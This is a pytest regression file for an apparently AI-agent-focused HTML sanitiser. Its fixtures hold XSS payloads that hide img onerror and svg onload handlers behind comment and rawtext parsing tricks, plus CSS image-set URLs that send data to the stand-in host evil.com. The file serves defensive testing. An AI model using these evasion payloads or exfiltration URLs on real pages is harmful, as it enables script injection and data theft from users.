"""Regressions: comments hiding event handlers, and image-set candidates after url()."""

import time

import pytest

from agentsec.middleware.validators import DangerousContentValidator, ExfilLinkValidator

HIDDEN_BY_COMMENT = [
    '<!-- <a title=" --><img src=x onerror=alert(1)>" -->',
    '<!--<a title="--><img src=x onerror=alert(1)>-->"',
    '<!-- <a title=" --><img src=x onerror=alert(1)><!-- " -->',
    "<!--<b x='--><svg onload=alert(1)>'-->",
    '<!-- <a title=" --!><img src=x onerror=alert(1)>"',
    "<!--> <img src=x onerror=alert(1)> -->",
    '<? <a title=" ><img src=x onerror=alert(1)>"',
    '<!x <a title=" ><img src=x onerror=alert(1)>">',
    '</ <a title=" ><img src=x onerror=alert(1)>">',
]


@pytest.mark.parametrize(
    "text", HIDDEN_BY_COMMENT, ids=[f"c{i}" for i in range(len(HIDDEN_BY_COMMENT))]
)
def test_comment_does_not_hide_event_handler(text):
    v = DangerousContentValidator()
    assert any(x.message.startswith("inline event handler") for x in v.check(text)), text
    assert "onerror=" not in v.sanitize(text) and "onload=" not in v.sanitize(text)


# "<!--" is not a comment inside RAWTEXT/RCDATA elements, and markdown renders an unclosed or
# invalid inline comment, PI or "</ " as text, so the img after it is live HTML.
NOT_A_COMMENT = [
    "<!-- <img src=x onerror=alert(1)> -->",
    "<!-- <img src=x onerror=alert(1)>",
    "hi <!-- <img src=x onerror=alert(1)>",
    "hi <!-- -- <img src=x onerror=alert(1)> -->",
    "hi <? <img src=x onerror=alert(1)>",
    "hi </ <img src=x onerror=alert(1)>",
    "<title><!--</title><img src=x onerror=alert(1)>-->",
    "<style><!--</style><img src=x onerror=alert(1)>-->",
    "<textarea><!--</textarea><img src=x onerror=alert(1)>-->",
    "<noscript><!--</noscript><img src=x onerror=alert(1)>-->",
    "<xmp><!--</xmp><img src=x onerror=alert(1)>-->",
]


@pytest.mark.parametrize("text", NOT_A_COMMENT, ids=[f"n{i}" for i in range(len(NOT_A_COMMENT))])
def test_handler_after_comment_opener_fails_closed(text):
    v = DangerousContentValidator()
    assert any(x.message.startswith("inline event handler") for x in v.check(text)), text
    assert "onerror=" not in v.sanitize(text)


def test_comment_scan_stays_linear():
    v = DangerousContentValidator()
    for chunk in ("<!--", "<!x", "<a<!--", "<!-- <a "):
        start = time.perf_counter()
        v.check(chunk * 20000)
        assert time.perf_counter() - start < 2, chunk


IMAGE_SET = [
    "<div style=\"background-image:image-set(url(a.png) 1x, '//evil.com/x?d=s' 2x)\">",
    "<div style=\"background-image:image-set(url(a.png) 1x, 'https://evil.com/x' 2x)\">",
    "<div style=\"background:-webkit-image-set(url('a.png') 1x, url(b.png) 2x, '//evil.com/x' 3x)\">",
]


@pytest.mark.parametrize("text", IMAGE_SET, ids=["proto-relative", "absolute", "webkit"])
def test_image_set_candidate_after_url_is_flagged_as_image(text):
    found = ExfilLinkValidator(allowed_hosts=["ok.com"]).check(text)
    assert any(x.message.startswith("external image URL") for x in found), found


def test_image_set_scan_stays_linear():
    v = ExfilLinkValidator(allowed_hosts=["ok.com"])
    start = time.perf_counter()
    v.check("<p style='image-set(url(" * 20000)
    assert time.perf_counter() - start < 2
